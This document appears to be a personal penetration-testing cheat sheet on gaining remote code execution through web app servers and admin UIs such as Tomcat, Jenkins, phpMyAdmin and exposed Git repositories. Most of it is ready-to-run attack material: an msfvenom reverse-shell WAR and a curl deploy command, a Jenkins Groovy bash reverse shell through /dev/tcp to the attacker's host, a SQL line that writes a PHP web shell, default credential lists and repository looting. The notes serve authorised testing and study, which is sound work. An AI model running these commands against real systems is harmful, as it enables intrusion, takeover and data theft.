#webapplications

When the web box isn't a CMS, it's often an **application server** or a management UI exposed on an odd HTTP port (8080, 8000, 8443, 8081, 9090…). Most of these give RCE through *intended* admin features once you get in — so the game is **default creds → built-in deploy/exec**. Always `searchsploit <product> <version>` too; the ROE permits public exploits.

## Apache Tomcat (often :8080)
```bash
curl -s -I http://<ip>:8080/            # Server: Apache-Coyote / Tomcat
# Manager app:
http://<ip>:8080/manager/html           # default creds: tomcat:tomcat, admin:admin, tomcat:s3cret
```
RCE = deploy a malicious WAR:
```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<you> LPORT=4444 -f war -o shell.war
# upload via Manager → Deploy, or:
curl -u tomcat:tomcat -T shell.war "http://<ip>:8080/manager/text/deploy?path=/shell"
# then browse http://<ip>:8080/shell/  with a listener running
```
Creds often live in `tomcat-users.xml` — grab it via [[Local File Inclusion]] if you have a read primitive.

## Jenkins (often :8080)
```bash
http://<ip>:8080/            # "Welcome to Jenkins"
```
- **Script Console** (`/script`, as admin) → instant RCE via Groovy:
  ```groovy
  "cat /etc/passwd".execute().text
  "bash -c 'bash -i >& /dev/tcp/<you>/4444 0>&1'".execute()
  ```
- Even unauthenticated, older Jenkins has known RCE CVEs (`searchsploit jenkins`). Build steps ("Execute shell") also run commands if you can create/configure a job.

## phpMyAdmin / Adminer (DB management UIs)
- Default/weak MySQL creds (`root:` blank, `root:root`) → log in → run SQL.
- RCE path: `SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/sh.php'` (needs FILE priv + writable webroot). `searchsploit adminer` (SSRF/file-read CVEs).

## Exposed Git / source leaks
```bash
curl -s http://<ip>/.git/HEAD           # if 200, the repo is exposed
# dump it:
git-dumper http://<ip>/.git/ ./loot
```
Source often contains DB creds, API keys, and the app's logic (find the real vuln offline). Also check `/.svn/`, `/.env`, `/config.php.bak`, `/backup.zip`.

## Other management UIs worth a default-cred try
GitLab, Grafana (`admin:admin`), Webmin, Zabbix, RabbitMQ (`guest:guest`), Kibana/Elasticsearch (`:9200` unauth), Portainer, Apache Struts (`searchsploit struts` — OGNL RCE).

## Approach for ANY unknown service UI
1. `curl -I` + load it in a browser → what product + version.
2. `searchsploit <product> <version>` and a quick web search for default creds.
3. Try default creds on the login.
4. Once in, find the intended "run code / deploy / query / upload" feature — that's your RCE.

---
Related: [[1. Where to even start]] · [[CMS Enumeration]] · [[Web Shells]] · [[Web Login Brute Force]] · [[Local File Inclusion]] · [[Initial Runlist]]
